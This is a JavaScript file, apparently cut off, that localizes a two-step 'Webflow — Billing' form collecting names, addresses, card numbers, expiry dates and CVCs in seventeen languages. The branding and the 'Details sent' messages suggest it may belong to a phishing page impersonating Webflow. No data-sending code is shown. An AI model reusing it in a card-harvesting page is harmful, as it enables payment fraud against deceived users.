document.addEventListener('DOMContentLoaded', () => {

  const q = selector => document.querySelector('.' + selector);

  const TRANSLATIONS = {
    en: {
      title: "Webflow — Billing",
      billingTitle: "Billing details",
      billingSub: "Enter your billing details to continue.",
      paymentTitle: "Payment method",
      paymentSub: "Enter your payment details to continue.",
      fullName: "Full name",
      address1: "Address line 1",
      city: "City",
      state: "State",
      postal: "Postal code",
      card: "Card number",
      expiry: "Expiration date",
      cvc: "Security code",
      fullNamePlaceholder: "Full name",
      address1Placeholder: "Address line 1",
      cityPlaceholder: "City",
      statePlaceholder: "State",
      postalPlaceholder: "Postal code",
      cardPlaceholder: "Card number",
      expiryPlaceholder: "MM / YYYY",
      cvcPlaceholder: "CVC",
      cancel: "Cancel",
      continue: "Continue",
      back: "Back",
      save: "Save",
      consent: "Your payment method will be saved to your account and used for future billing.",
      note: "This will update the default payment method used for all subscriptions in this workspace.",
      sending: "Sending your details…",
      sent: "Details sent.",
      sendFailed: "Couldn't reach the server. Try again.",
      errors: {
        fullName: "Enter your full name.",
        address: "Enter your billing address.",
        city: "Enter your city.",
        state: "Enter your state.",
        postal: "Enter a valid postal code.",
        cardEmpty: "Enter your card number.",
        cardIncomplete: "Enter the complete card number.",
        cardInvalid: "Check your card number.",
        expiryInvalid: "Enter a valid expiration date.",
        expiryMonth: "Enter a valid expiration month.",
        cvc: "Enter a valid security code."
      }
    },
    fr: {
      title: "Webflow — Facturation",
      billingTitle: "Coordonnées de facturation",
      billingSub: "Saisissez vos coordonnées de facturation pour continuer.",
      paymentTitle: "Mode de paiement",
      paymentSub: "Saisissez vos informations de paiement pour continuer.",
      fullName: "Nom complet",
      address1: "Adresse ligne 1",
      city: "Ville",
      state: "État",
      postal: "Code postal",
      card: "Numéro de carte",
      expiry: "Date d’expiration",
      cvc: "Cryptogramme",
      fullNamePlaceholder: "Nom complet",
      address1Placeholder: "Adresse ligne 1",
      cityPlaceholder: "Ville",
      statePlaceholder: "État",
      postalPlaceholder: "Code postal",
      cardPlaceholder: "Numéro de carte",
      expiryPlaceholder: "MM / AAAA",
      cvcPlaceholder: "CVC",
      cancel: "Annuler",
      continue: "Continuer",
      back: "Retour",
      save: "Enregistrer",
      consent: "Votre mode de paiement sera enregistré sur votre compte et utilisé pour les futures facturations.",
      note: "Cela remplacera le moyen de paiement par défaut de tous les abonnements de cet espace de travail.",
      sending: "Envoi de vos informations…",
      sent: "Informations envoyées.",
      sendFailed: "Serveur injoignable. Réessayez.",
      errors: {
        fullName: "Saisissez votre nom complet.",
        address: "Saisissez votre adresse de facturation.",
        city: "Saisissez votre ville.",
        state: "Saisissez votre état.",
        postal: "Saisissez un code postal valide.",
        cardEmpty: "Saisissez votre numéro de carte.",
        cardIncomplete: "Saisissez le numéro de carte complet.",
        cardInvalid: "Vérifiez votre numéro de carte.",
        expiryInvalid: "Saisissez une date d’expiration valide.",
        expiryMonth: "Saisissez un mois d’expiration valide.",
        cvc: "Saisissez un code de sécurité valide."
      }
    },
    es: {
      title: "Webflow — Facturación",
      billingTitle: "Datos de facturación",
      billingSub: "Introduce tus datos de facturación para continuar.",
      paymentTitle: "Método de pago",
      paymentSub: "Introduce tus datos de pago para continuar.",
      fullName: "Nombre completo",
      address1: "Dirección, línea 1",
      city: "Ciudad",
      state: "Estado",
      postal: "Código postal",
      card: "Número de tarjeta",
      expiry: "Fecha de caducidad",
      cvc: "Código de seguridad",
      fullNamePlaceholder: "Nombre completo",
      address1Placeholder: "Dirección, línea 1",
      cityPlaceholder: "Ciudad",
      statePlaceholder: "Estado",
      postalPlaceholder: "Código postal",
      cardPlaceholder: "Número de tarjeta",
      expiryPlaceholder: "MM / AAAA",
      cvcPlaceholder: "CVC",
      cancel: "Cancelar",
      continue: "Continuar",
      back: "Atrás",
      save: "Guardar",
      consent: "Tu método de pago se guardará en tu cuenta y podrá utilizarse para futuras facturaciones.",
      note: "Esto actualizará el método de pago predeterminado de todas las suscripciones de este espacio de trabajo.",
      sending: "Enviando tus datos…",
      sent: "Datos enviados.",
      sendFailed: "No se pudo conectar. Inténtalo de nuevo.",
      errors: {
        fullName: "Introduce tu nombre completo.",
        address: "Introduce tu dirección de facturación.",
        city: "Introduce tu ciudad.",
        state: "Introduce tu estado.",
        postal: "Introduce un código postal válido.",
        cardEmpty: "Introduce tu número de tarjeta.",
        cardIncomplete: "Introduce el número de tarjeta completo.",
        cardInvalid: "Comprueba tu número de tarjeta.",
        expiryInvalid: "Introduce una fecha de caducidad válida.",
        expiryMonth: "Introduce un mes de caducidad válido.",
        cvc: "Introduce un código de seguridad válido."
      }
    },
    de: {
      title: "Webflow — Abrechnung",
      billingTitle: "Rechnungsdaten",
      billingSub: "Gib deine Rechnungsdaten ein, um fortzufahren.",
      paymentTitle: "Zahlungsmethode",
      paymentSub: "Gib deine Zahlungsdaten ein, um fortzufahren.",
      fullName: "Vollständiger Name",
      address1: "Adresszeile 1",
      city: "Stadt",
      state: "Bundesland",
      postal: "Postleitzahl",
      card: "Kartennummer",
      expiry: "Ablaufdatum",
      cvc: "Sicherheitscode",
      fullNamePlaceholder: "Vollständiger Name",
      address1Placeholder: "Adresszeile 1",
      cityPlaceholder: "Stadt",
      statePlaceholder: "Bundesland",
      postalPlaceholder: "Postleitzahl",
      cardPlaceholder: "Kartennummer",
      expiryPlaceholder: "MM / JJJJ",
      cvcPlaceholder: "CVC",
      cancel: "Abbrechen",
      continue: "Weiter",
      back: "Zurück",
      save: "Speichern",
      consent: "Deine Zahlungsmethode wird in deinem Konto gespeichert und für zukünftige Abrechnungen verwendet.",
      note: "Damit wird die Standard-Zahlungsmethode für alle Abos in diesem Workspace aktualisiert.",
      sending: "Daten werden gesendet…",
      sent: "Daten gesendet.",
      sendFailed: "Server nicht erreichbar. Erneut versuchen.",
      errors: {
        fullName: "Gib deinen vollständigen Namen ein.",
        address: "Gib deine Rechnungsadresse ein.",
        city: "Gib deine Stadt ein.",
        state: "Gib dein Bundesland ein.",
        postal: "Gib eine gültige Postleitzahl ein.",
        cardEmpty: "Gib deine Kartennummer ein.",
        cardIncomplete: "Gib die vollständige Kartennummer ein.",
        cardInvalid: "Überprüfe deine Kartennummer.",
        expiryInvalid: "Gib ein gültiges Ablaufdatum ein.",
        expiryMonth: "Gib einen gültigen Ablaufmonat ein.",
        cvc: "Gib einen gültigen Sicherheitscode ein."
      }
    },
    it: {
      title: "Webflow — Fatturazione",
      billingTitle: "Dati di fatturazione",
      billingSub: "Inserisci i dati di fatturazione per continuare.",
      paymentTitle: "Metodo di pagamento",
      paymentSub: "Inserisci i dati di pagamento per continuare.",
      fullName: "Nome e cognome",
      address1: "Indirizzo, riga 1",
      city: "Città",
      state: "Stato",
      postal: "CAP",
      card: "Numero carta",
      expiry: "Data di scadenza",
      cvc: "Codice di sicurezza",
      fullNamePlaceholder: "Nome e cognome",
      address1Placeholder: "Indirizzo, riga 1",
      cityPlaceholder: "Città",
      statePlaceholder: "Stato",
      postalPlaceholder: "CAP",
      cardPlaceholder: "Numero carta",
      expiryPlaceholder: "MM / AAAA",
      cvcPlaceholder: "CVC",
      cancel: "Annulla",
      continue: "Continua",
      back: "Indietro",
      save: "Salva",
      consent: "Il tuo metodo di pagamento verrà salvato nel tuo account e utilizzato per le fatturazioni future.",
      note: "Questo aggiornerà il metodo di pagamento predefinito di tutti gli abbonamenti di questo workspace.",
      sending: "Invio dei dati…",
      sent: "Dati inviati.",
      sendFailed: "Server non raggiungibile. Riprova.",
      errors: {
        fullName: "Inserisci il tuo nome completo.",
        address: "Inserisci il tuo indirizzo di fatturazione.",
        city: "Inserisci la tua città.",
        state: "Inserisci il tuo stato.",
        postal: "Inserisci un CAP valido.",
        cardEmpty: "Inserisci il numero della carta.",
        cardIncomplete: "Inserisci il numero completo della carta.",
        cardInvalid: "Controlla il numero della carta.",
        expiryInvalid: "Inserisci una data di scadenza valida.",
        expiryMonth: "Inserisci un mese di scadenza valido.",
        cvc: "Inserisci un codice di sicurezza valido."
      }
    },
    pt: {
      title: "Webflow — Faturamento",
      billingTitle: "Dados de faturamento",
      billingSub: "Insira seus dados de faturamento para continuar.",
      paymentTitle: "Método de pagamento",
      paymentSub: "Insira seus dados de pagamento para continuar.",
      fullName: "Nome completo",
      address1: "Endereço, linha 1",
      city: "Cidade",
      state: "Estado",
      postal: "Código postal",
      card: "Número do cartão",
      expiry: "Data de validade",
      cvc: "Código de segurança",
      fullNamePlaceholder: "Nome completo",
      address1Placeholder: "Endereço, linha 1",
      cityPlaceholder: "Cidade",
      statePlaceholder: "Estado",
      postalPlaceholder: "Código postal",
      cardPlaceholder: "Número do cartão",
      expiryPlaceholder: "MM / AAAA",
      cvcPlaceholder: "CVC",
      cancel: "Cancelar",
      continue: "Continuar",
      back: "Voltar",
      save: "Salvar",
      consent: "Seu método de pagamento será salvo na sua conta e poderá ser usado para futuras cobranças.",
      note: "Isso atualizará o método de pagamento padrão de todas as assinaturas deste workspace.",
      sending: "Enviando seus dados…",
      sent: "Dados enviados.",
      sendFailed: "Servidor indisponível. Tente novamente.",
      errors: {
        fullName: "Insira seu nome completo.",
        address: "Insira seu endereço de faturamento.",
        city: "Insira sua cidade.",
        state: "Insira seu estado.",
        postal: "Insira um código postal válido.",
        cardEmpty: "Insira o número do cartão.",
        cardIncomplete: "Insira o número completo do cartão.",
        cardInvalid: "Verifique o número do cartão.",
        expiryInvalid: "Insira uma data de validade válida.",
        expiryMonth: "Insira um mês de validade válido.",
        cvc: "Insira um código de segurança válido."
      }
    },
    nl: {
      title: "Webflow — Facturering",
      billingTitle: "Factuurgegevens",
      billingSub: "Vul je factuurgegevens in om door te gaan.",
      paymentTitle: "Betaalmethode",
      paymentSub: "Vul je betaalgegevens in om door te gaan.",
      fullName: "Volledige naam",
      address1: "Adresregel 1",
      city: "Plaats",
      state: "Provincie",
      postal: "Postcode",
      card: "Kaartnummer",
      expiry: "Vervaldatum",
      cvc: "Beveiligingscode",
      fullNamePlaceholder: "Volledige naam",
      address1Placeholder: "Adresregel 1",
      cityPlaceholder: "Plaats",
      statePlaceholder: "Provincie",
      postalPlaceholder: "Postcode",
      cardPlaceholder: "Kaartnummer",
      expiryPlaceholder: "MM / JJJJ",
      cvcPlaceholder: "CVC",
      cancel: "Annuleren",
      continue: "Doorgaan",
      back: "Terug",
      save: "Opslaan",
      consent: "Je betaalmethode wordt opgeslagen in je account en kan voor toekomstige facturering worden gebruikt.",
      note: "Hiermee wordt de standaardbetaalmethode voor alle abonnementen in deze workspace bijgewerkt.",
      sending: "Je gegevens worden verzonden…",
      sent: "Gegevens verzonden.",
      sendFailed: "Server onbereikbaar. Probeer opnieuw.",
      errors: {
        fullName: "Vul je volledige naam in.",
        address: "Vul je factuuradres in.",
        city: "Vul je plaats in.",
        state: "Vul je provincie in.",
        postal: "Vul een geldige postcode in.",
        cardEmpty: "Vul je kaartnummer in.",
        cardIncomplete: "Vul het volledige kaartnummer in.",
        cardInvalid: "Controleer je kaartnummer.",
        expiryInvalid: "Vul een geldige vervaldatum in.",
        expiryMonth: "Vul een geldige vervalmaand in.",
        cvc: "Vul een geldige beveiligingscode in."
      }
    },
    tr: {
      title: "Webflow — Faturalandırma",
      billingTitle: "Fatura bilgileri",
      billingSub: "Devam etmek için fatura bilgilerinizi girin.",
      paymentTitle: "Ödeme yöntemi",
      paymentSub: "Devam etmek için ödeme bilgilerinizi girin.",
      fullName: "Ad soyad",
      address1: "Adres satırı 1",
      city: "Şehir",
      state: "Eyalet",
      postal: "Posta kodu",
      card: "Kart numarası",
      expiry: "Son kullanma tarihi",
      cvc: "Güvenlik kodu",
      fullNamePlaceholder: "Ad soyad",
      address1Placeholder: "Adres satırı 1",
      cityPlaceholder: "Şehir",
      statePlaceholder: "Eyalet",
      postalPlaceholder: "Posta kodu",
      cardPlaceholder: "Kart numarası",
      expiryPlaceholder: "AA / YYYY",
      cvcPlaceholder: "CVC",
      cancel: "İptal",
      continue: "Devam et",
      back: "Geri",
      save: "Kaydet",
      consent: "Ödeme yönteminiz hesabınıza kaydedilecek ve gelecekteki faturalandırmalarda kullanılabilecektir.",
      note: "Bu, bu çalışma alanındaki tüm abonelikler için varsayılan ödeme yöntemini günceller.",
      sending: "Bilgileriniz gönderiliyor…",
      sent: "Bilgiler gönderildi.",
      sendFailed: "Sunucuya ulaşılamadı. Tekrar deneyin.",
      errors: {
        fullName: "Ad soyadınızı girin.",
        address: "Fatura adresinizi girin.",
        city: "Şehrinizi girin.",
        state: "Eyaletinizi girin.",
        postal: "Geçerli bir posta kodu girin.",
        cardEmpty: "Kart numaranızı girin.",
        cardIncomplete: "Kart numarasının tamamını girin.",
        cardInvalid: "Kart numaranızı kontrol edin.",
        expiryInvalid: "Geçerli bir son kullanma tarihi girin.",
        expiryMonth: "Geçerli bir son kullanma ayı girin.",
        cvc: "Geçerli bir güvenlik kodu girin."
      }
    },
    pl: {
      title: "Webflow — Rozliczenia",
      billingTitle: "Dane rozliczeniowe",
      billingSub: "Wprowadź dane rozliczeniowe, aby kontynuować.",
      paymentTitle: "Metoda płatności",
      paymentSub: "Wprowadź dane płatności, aby kontynuować.",
      fullName: "Imię i nazwisko",
      address1: "Adres, wiersz 1",
      city: "Miasto",
      state: "Województwo",
      postal: "Kod pocztowy",
      card: "Numer karty",
      expiry: "Data ważności",
      cvc: "Kod zabezpieczający",
      fullNamePlaceholder: "Imię i nazwisko",
      address1Placeholder: "Adres, wiersz 1",
      cityPlaceholder: "Miasto",
      statePlaceholder: "Województwo",
      postalPlaceholder: "Kod pocztowy",
      cardPlaceholder: "Numer karty",
      expiryPlaceholder: "MM / RRRR",
      cvcPlaceholder: "CVC",
      cancel: "Anuluj",
      continue: "Kontynuuj",
      back: "Wstecz",
      save: "Zapisz",
      consent: "Twoja metoda płatności zostanie zapisana na koncie i może być używana do przyszłych rozliczeń.",
      note: "Spowoduje to aktualizację domyślnej metody płatności dla wszystkich subskrypcji w tym obszarze roboczym.",
      sending: "Wysyłanie danych…",
      sent: "Dane wysłane.",
      sendFailed: "Brak połączenia z serwerem. Spróbuj ponownie.",
      errors: {
        fullName: "Wpisz swoje imię i nazwisko.",
        address: "Wpisz adres rozliczeniowy.",
        city: "Wpisz swoje miasto.",
        state: "Wpisz województwo.",
        postal: "Wpisz prawidłowy kod pocztowy.",
        cardEmpty: "Wpisz numer karty.",
        cardIncomplete: "Wpisz pełny numer karty.",
        cardInvalid: "Sprawdź numer karty.",
        expiryInvalid: "Wpisz prawidłową datę ważności.",
        expiryMonth: "Wpisz prawidłowy miesiąc ważności.",
        cvc: "Wpisz prawidłowy kod zabezpieczający."
      }
    },
    ru: {
      title: "Webflow — Оплата",
      billingTitle: "Платёжные данные",
      billingSub: "Введите платёжные данные, чтобы продолжить.",
      paymentTitle: "Способ оплаты",
      paymentSub: "Введите платёжные данные, чтобы продолжить.",
      fullName: "Полное имя",
      address1: "Адрес, строка 1",
      city: "Город",
      state: "Область",
      postal: "Почтовый индекс",
      card: "Номер карты",
      expiry: "Срок действия",
      cvc: "Код безопасности",
      fullNamePlaceholder: "Полное имя",
      address1Placeholder: "Адрес, строка 1",
      cityPlaceholder: "Город",
      statePlaceholder: "Область",
      postalPlaceholder: "Почтовый индекс",
      cardPlaceholder: "Номер карты",
      expiryPlaceholder: "ММ / ГГГГ",
      cvcPlaceholder: "CVC",
      cancel: "Отмена",
      continue: "Продолжить",
      back: "Назад",
      save: "Сохранить",
      consent: "Ваш способ оплаты будет сохранён в аккаунте и может использоваться для будущих платежей.",
      note: "Это обновит способ оплаты по умолчанию для всех подписок в этом рабочем пространстве.",
      sending: "Отправка данных…",
      sent: "Данные отправлены.",
      sendFailed: "Сервер недоступен. Повторите попытку.",
      errors: {
        fullName: "Введите полное имя.",
        address: "Введите платёжный адрес.",
        city: "Введите город.",
        state: "Введите область.",
        postal: "Введите действительный почтовый индекс.",
        cardEmpty: "Введите номер карты.",
        cardIncomplete: "Введите полный номер карты.",
        cardInvalid: "Проверьте номер карты.",
        expiryInvalid: "Введите действительный срок действия.",
        expiryMonth: "Введите действительный месяц.",
        cvc: "Введите действительный код безопасности."
      }
    },
    uk: {
      title: "Webflow — Оплата",
      billingTitle: "Платіжні дані",
      billingSub: "Введіть платіжні дані, щоб продовжити.",
      paymentTitle: "Спосіб оплати",
      paymentSub: "Введіть платіжні дані, щоб продовжити.",
      fullName: "Повне ім’я",
      address1: "Адреса, рядок 1",
      city: "Місто",
      state: "Область",
      postal: "Поштовий індекс",
      card: "Номер картки",
      expiry: "Термін дії",
      cvc: "Код безпеки",
      fullNamePlaceholder: "Повне ім’я",
      address1Placeholder: "Адреса, рядок 1",
      cityPlaceholder: "Місто",
      statePlaceholder: "Область",
      postalPlaceholder: "Поштовий індекс",
      cardPlaceholder: "Номер картки",
      expiryPlaceholder: "ММ / РРРР",
      cvcPlaceholder: "CVC",
      cancel: "Скасувати",
      continue: "Продовжити",
      back: "Назад",
      save: "Зберегти",
      consent: "Ваш спосіб оплати буде збережено в обліковому записі та може використовуватися для майбутніх платежів.",
      note: "Це оновить спосіб оплати за замовчуванням для всіх підписок у цьому робочому просторі.",
      sending: "Надсилання даних…",
      sent: "Дані надіслано.",
      sendFailed: "Сервер недоступний. Спробуйте ще раз.",
      errors: {
        fullName: "Введіть повне ім’я.",
        address: "Введіть платіжну адресу.",
        city: "Введіть місто.",
        state: "Введіть область.",
        postal: "Введіть дійсний поштовий індекс.",
        cardEmpty: "Введіть номер картки.",
        cardIncomplete: "Введіть повний номер картки.",
        cardInvalid: "Перевірте номер картки.",
        expiryInvalid: "Введіть дійсний термін дії.",
        expiryMonth: "Введіть дійсний місяць.",
        cvc: "Введіть дійсний код безпеки."
      }
    },
    ar: {
      title: "Webflow — الفوترة",
      billingTitle: "بيانات الفوترة",
      billingSub: "أدخل بيانات الفوترة للمتابعة.",
      paymentTitle: "طريقة الدفع",
      paymentSub: "أدخل بيانات الدفع للمتابعة.",
      fullName: "الاسم الكامل",
      address1: "العنوان، السطر 1",
      city: "المدينة",
      state: "الولاية",
      postal: "الرمز البريدي",
      card: "رقم البطاقة",
      expiry: "تاريخ الانتهاء",
      cvc: "رمز الأمان",
      fullNamePlaceholder: "الاسم الكامل",
      address1Placeholder: "العنوان، السطر 1",
      cityPlaceholder: "المدينة",
      statePlaceholder: "الولاية",
      postalPlaceholder: "الرمز البريدي",
      cardPlaceholder: "رقم البطاقة",
      expiryPlaceholder: "MM / YYYY",
      cvcPlaceholder: "CVC",
      cancel: "إلغاء",
      continue: "متابعة",
      back: "رجوع",
      save: "حفظ",
      consent: "سيتم حفظ طريقة الدفع في حسابك وقد تُستخدم للفوترة المستقبلية.",
      note: "سيؤدي هذا إلى تحديث طريقة الدفع الافتراضية لجميع الاشتراكات في مساحة العمل هذه.",
      sending: "جارٍ إرسال بياناتك…",
      sent: "تم إرسال البيانات.",
      sendFailed: "تعذر الوصول إلى الخادم. حاول مرة أخرى.",
      errors: {
        fullName: "أدخل اسمك الكامل.",
        address: "أدخل عنوان الفوترة.",
        city: "أدخل مدينتك.",
        state: "أدخل ولايتك.",
        postal: "أدخل رمزًا بريديًا صالحًا.",
        cardEmpty: "أدخل رقم البطاقة.",
        cardIncomplete: "أدخل رقم البطاقة كاملًا.",
        cardInvalid: "تحقق من رقم البطاقة.",
        expiryInvalid: "أدخل تاريخ انتهاء صالحًا.",
        expiryMonth: "أدخل شهر انتهاء صالحًا.",
        cvc: "أدخل رمز أمان صالحًا."
      }
    },
    he: {
      title: "Webflow — חיוב",
      billingTitle: "פרטי חיוב",
      billingSub: "הזן את פרטי החיוב שלך כדי להמשיך.",
      paymentTitle: "אמצעי תשלום",
      paymentSub: "הזן את פרטי התשלום שלך כדי להמשיך.",
      fullName: "שם מלא",
      address1: "כתובת, שורה 1",
      city: "עיר",
      state: "מדינה",
      postal: "מיקוד",
      card: "מספר כרטיס",
      expiry: "תאריך תפוגה",
      cvc: "קוד אבטחה",
      fullNamePlaceholder: "שם מלא",
      address1Placeholder: "כתובת, שורה 1",
      cityPlaceholder: "עיר",
      statePlaceholder: "מדינה",
      postalPlaceholder: "מיקוד",
      cardPlaceholder: "מספר כרטיס",
      expiryPlaceholder: "MM / YYYY",
      cvcPlaceholder: "CVC",
      cancel: "ביטול",
      continue: "המשך",
      back: "חזרה",
      save: "שמור",
      consent: "אמצעי התשלום שלך יישמר בחשבונך וניתן יהיה להשתמש בו לחיובים עתידיים.",
      note: "פעולה זו תעדכן את אמצעי התשלום המוגדר כברירת מחדל בכל המנויים בסביבת העבודה הזו.",
      sending: "הפרטים נשלחים…",
      sent: "הפרטים נשלחו.",
      sendFailed: "לא ניתן להגיע לשרת. נסה שוב.",
      errors: {
        fullName: "הזן את שמך המלא.",
        address: "הזן את כתובת החיוב שלך.",
        city: "הזן את העיר שלך.",
        state: "הזן את המדינה שלך.",
        postal: "הזן מיקוד תקין.",
        cardEmpty: "הזן את מספר הכרטיס.",
        cardIncomplete: "הזן את מספר הכרטיס המלא.",
        cardInvalid: "בדוק את מספר הכרטיס.",
        expiryInvalid: "הזן תאריך תפוגה תקין.",
        expiryMonth: "הזן חודש תפוגה תקין.",
        cvc: "הזן קוד אבטחה תקין."
      }
    },
    ja: {
      title: "Webflow — 請求情報",
      billingTitle: "請求情報",
      billingSub: "続行するには請求情報を入力してください。",
      paymentTitle: "お支払い方法",
      paymentSub: "続行するには支払い情報を入力してください。",
      fullName: "氏名",
      address1: "住所1",
      city: "市区町村",
      state: "都道府県",
      postal: "郵便番号",
      card: "カード番号",
      expiry: "有効期限",
      cvc: "セキュリティコード",
      fullNamePlaceholder: "氏名",
      address1Placeholder: "住所1",
      cityPlaceholder: "市区町村",
      statePlaceholder: "都道府県",
      postalPlaceholder: "郵便番号",
      cardPlaceholder: "カード番号",
      expiryPlaceholder: "MM / YYYY",
      cvcPlaceholder: "CVC",
      cancel: "キャンセル",
      continue: "続行",
      back: "戻る",
      save: "保存",
      consent: "お支払い方法はアカウントに保存され、今後の請求に使用される場合があります。",
      note: "このワークスペース内のすべてのサブスクリプションの既定の支払い方法が更新されます。",
      sending: "送信中…",
      sent: "送信しました。",
      sendFailed: "サーバーに接続できません。もう一度お試しください。",
      errors: {
        fullName: "氏名を入力してください。",
        address: "請求先住所を入力してください。",
        city: "市区町村を入力してください。",
        state: "都道府県を入力してください。",
        postal: "有効な郵便番号を入力してください。",
        cardEmpty: "カード番号を入力してください。",
        cardIncomplete: "カード番号をすべて入力してください。",
        cardInvalid: "カード番号を確認してください。",
        expiryInvalid: "有効な有効期限を入力してください。",
        expiryMonth: "有効な月を入力してください。",
        cvc: "有効なセキュリティコードを入力してください。"
      }
    },
    ko: {
      title: "Webflow — 청구",
      billingTitle: "청구 정보",
      billingSub: "계속하려면 청구 정보를 입력하세요.",
      paymentTitle: "결제 수단",
      paymentSub: "계속하려면 결제 정보를 입력하세요.",
      fullName: "이름",
      address1: "주소 1",
      city: "도시",
      state: "주/도",
      postal: "우편번호",
      card: "카드 번호",
      expiry: "유효기간",
      cvc: "보안 코드",
      fullNamePlaceholder: "이름",
      address1Placeholder: "주소 1",
      cityPlaceholder: "도시",
      statePlaceholder: "주/도",
      postalPlaceholder: "우편번호",
      cardPlaceholder: "카드 번호",
      expiryPlaceholder: "MM / YYYY",
      cvcPlaceholder: "CVC",
      cancel: "취소",
      continue: "계속",
      back: "뒤로",
      save: "저장",
      consent: "결제 수단은 계정에 저장되며 향후 결제에 사용될 수 있습니다.",
      note: "이 작업 공간의 모든 구독에 사용되는 기본 결제 수단이 업데이트됩니다.",
      sending: "전송 중…",
      sent: "전송되었습니다.",
      sendFailed: "서버에 연결할 수 없습니다. 다시 시도하세요.",
      errors: {
        fullName: "이름을 입력하세요.",
        address: "청구지 주소를 입력하세요.",
        city: "도시를 입력하세요.",
        state: "주/도를 입력하세요.",
        postal: "유효한 우편번호를 입력하세요.",
        cardEmpty: "카드 번호를 입력하세요.",
        cardIncomplete: "카드 번호를 모두 입력하세요.",
        cardInvalid: "카드 번호를 확인하세요.",
        expiryInvalid: "유효한 유효기간을 입력하세요.",
        expiryMonth: "유효한 월을 입력하세요.",
        cvc: "유효한 보안 코드를 입력하세요."
      }
    },
    zh: {
      title: "Webflow — 账单",
      billingTitle: "账单信息",
      billingSub: "请输入账单信息以继续。",
      paymentTitle: "付款方式",
      paymentSub: "请输入付款信息以继续。",
      fullName: "姓名",
      address1: "地址第 1 行",
      city: "城市",
      state: "州/省",
      postal: "邮政编码",
      card: "卡号",
      expiry: "有效期",
      cvc: "安全码",
      fullNamePlaceholder: "姓名",
      address1Placeholder: "地址第 1 行",
      cityPlaceholder: "城市",
      statePlaceholder: "州/省",
      postalPlaceholder: "邮政编码",
      cardPlaceholder: "卡号",
      expiryPlaceholder: "MM / YYYY",
      cvcPlaceholder: "CVC",
      cancel: "取消",
      continue: "继续",
      back: "返回",
      save: "保存",
      consent: "您的付款方式将保存到您的帐户中，并可能用于未来的账单。",
      note: "这将更新此工作区中所有订阅使用的默认付款方式。",
      sending: "正在发送…",
      sent: "已发送。",
      sendFailed: "无法连接服务器，请重试。",
      errors: {
        fullName: "请输入您的姓名。",
        address: "请输入您的账单地址。",
        city: "请输入您的城市。",
        state: "请输入您的州/省。",
        postal: "请输入有效的邮政编码。",
        cardEmpty: "请输入卡号。",
        cardIncomplete: "请输入完整的卡号。",
        cardInvalid: "请检查卡号。",
        expiryInvalid: "请输入有效的有效期。",
        expiryMonth: "请输入有效的月份。",
        cvc: "请输入有效的安全码。"
      }
    },
    hi: {
      title: "Webflow — बिलिंग",
      billingTitle: "बिलिंग विवरण",
      billingSub: "जारी रखने के लिए अपना बिलिंग विवरण दर्ज करें।",
      paymentTitle: "भुगतान विधि",
      paymentSub: "जारी रखने के लिए अपने भुगतान विवरण दर्ज करें।",
      fullName: "पूरा नाम",
      address1: "पता पंक्ति 1",
      city: "शहर",
      state: "राज्य",
      postal: "पिन कोड",
      card: "कार्ड नंबर",
      expiry: "समाप्ति तिथि",
      cvc: "सुरक्षा कोड",
      fullNamePlaceholder: "पूरा नाम",
      address1Placeholder: "पता पंक्ति 1",
      cityPlaceholder: "शहर",
      statePlaceholder: "राज्य",
      postalPlaceholder: "पिन कोड",
      cardPlaceholder: "कार्ड नंबर",
      expiryPlaceholder: "MM / YYYY",
      cvcPlaceholder: "CVC",
      cancel: "रद्द करें",
      continue: "जारी रखें",
      back: "वापस",
      save: "सहेजें",
      consent: "आपकी भुगतान विधि आपके खाते में सहेजी जाएगी और भविष्य की बिलिंग के लिए उपयोग की जा सकती है।",
      note: "यह इस वर्कस्पेस की सभी सदस्यताओं के लिए डिफ़ॉल्ट भुगतान विधि अपडेट करेगा।",
      sending: "भेजा जा रहा है…",
      sent: "भेज दिया गया।",
      sendFailed: "सर्वर उपलब्ध नहीं। फिर से प्रयास करें।",
      errors: {
        fullName: "अपना पूरा नाम दर्ज करें।",
        address: "अपना बिलिंग पता दर्ज करें।",
        city: "अपना शहर दर्ज करें।",
        state: "अपना राज्य दर्ज करें।",
        postal: "मान्य पिन कोड दर्ज करें।",
        cardEmpty: "कार्ड नंबर दर्ज करें।",
        cardIncomplete: "पूरा कार्ड नंबर दर्ज करें।",
        cardInvalid: "अपना कार्ड नंबर जाँचें।",
        expiryInvalid: "मान्य समाप्ति तिथि दर्ज करें।",
        expiryMonth: "मान्य समाप्ति महीना दर्ज करें।",
        cvc: "मान्य सुरक्षा कोड दर्ज करें।"
      }
    }
  };

  const COUNTRY_LANGUAGE = {
    MA:"fr", FR:"fr", BE:"fr", LU:"fr", CA:"fr",
    ES:"es", MX:"es", AR:"es", CL:"es", CO:"es",
    DE:"de", AT:"de", CH:"de",
    IT:"it",
    PT:"pt", BR:"pt",
    NL:"nl",
    TR:"tr",
    PL:"pl",
    RU:"ru",
    UA:"uk",
    SA:"ar", AE:"ar", EG:"ar", QA:"ar", KW:"ar",
    IL:"he",
    JP:"ja",
    KR:"ko",
    CN:"zh", TW:"zh", HK:"zh",
    IN:"hi"
  };

  let CURRENT_LANGUAGE = "en";

  function normalizeLanguage(value) {
    if (!value) return null;
    const code = value.toLowerCase().split("-")[0];
    return TRANSLATIONS[code] ? code : null;
  }

  function tt(key) {
    const pack = TRANSLATIONS[CURRENT_LANGUAGE] || TRANSLATIONS.en;
    return pack[key] || TRANSLATIONS.en[key];
  }

  function setLanguage(lang) {
    const locale = normalizeLanguage(lang) || "en";
    CURRENT_LANGUAGE = locale;
    const t = TRANSLATIONS[locale];

    document.documentElement.lang = locale;
    document.documentElement.dir = ["ar", "he"].includes(locale) ? "rtl" : "ltr";
    document.title = t.title;

    document.querySelector('#step1 h1').textContent = t.billingTitle;
    document.querySelector('#step1 .sub').textContent = t.billingSub;
    document.querySelector('#step2 h1').textContent = t.paymentTitle;
    document.querySelector('#step2 .sub').textContent = t.paymentSub;

    const map = {
      'name': ['fullName', 'fullNamePlaceholder'],
      'address-line1': ['address1', 'address1Placeholder'],
      'address-level2': ['city', 'cityPlaceholder'],
      'address-level1': ['state', 'statePlaceholder'],
      'postal-code': ['postal', 'postalPlaceholder'],
      'cc-number': ['card', 'cardPlaceholder'],
      'cc-exp': ['expiry', 'expiryPlaceholder'],
      'cc-csc': ['cvc', 'cvcPlaceholder']
    };

    for (const [cls, [labelKey, placeholderKey]] of Object.entries(map)) {
      const input = q(cls);
      if (!input) continue;

      const label = input.closest('.field')?.querySelector('label');
      if (label) {
        const textNode = [...label.childNodes].find(
          node => node.nodeType === Node.TEXT_NODE && node.textContent.trim()
        );
        if (textNode) textNode.textContent = t[labelKey] + " ";
        else label.insertBefore(document.createTextNode(t[labelKey] + " "), label.firstChild);
      }

      input.placeholder = t[placeholderKey];
    }

    document.getElementById('continueButton').textContent = t.continue;
